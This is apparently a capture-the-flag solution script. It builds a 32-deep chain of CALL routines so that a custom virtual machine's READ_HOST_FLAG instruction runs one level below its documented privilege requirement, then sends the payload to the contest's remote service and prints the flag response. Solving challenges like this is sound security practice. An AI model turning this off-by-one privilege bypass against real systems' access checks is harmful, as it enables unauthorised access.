#!/usr/bin/env python3
"""Generate bytecode for the level-32 READ_HOST_FLAG carve-out."""

from __future__ import annotations

import argparse
import socket
import sys


def payload() -> str:
    # At level 32, READ_HOST_FLAG accepts us although the manual calls
    # kernel level 33.  Each CALL needs a unique return site so assemble a
    # linear chain of 32 small routines.
    lines = ["main:", "    CALL level_1", "    HALT"]
    for i in range(1, 33):
        lines.append(f"level_{i}:")
        if i < 32:
            lines.append(f"    CALL level_{i + 1}")
        else:
            lines.append("    READ_HOST_FLAG")
        lines.append("    RET")
    return "\n".join(lines)


def remote(host: str, port: int, token: str) -> str:
    with socket.create_connection((host, port), timeout=15) as s:
        s.settimeout(15)
        received = b""
        while b"Token: " not in received:
            chunk = s.recv(4096)
            if not chunk:
                raise RuntimeError("service closed before token prompt")
            received += chunk
        s.sendall(token.encode() + b"\n" + payload().encode() + b"\n.\n")
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            received += chunk
    return received.decode("utf-8", "replace")


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--emit", action="store_true", help="print bytecode only")
    parser.add_argument("--remote", metavar="TOKEN", help="run against the live service")
    args = parser.parse_args()
    if args.emit:
        print(payload())
    elif args.remote:
        print(remote("thirty-two-steps-down.pointeroverflowctf.com", 9006, args.remote))
    else:
        print(payload())


if __name__ == "__main__":
    main()
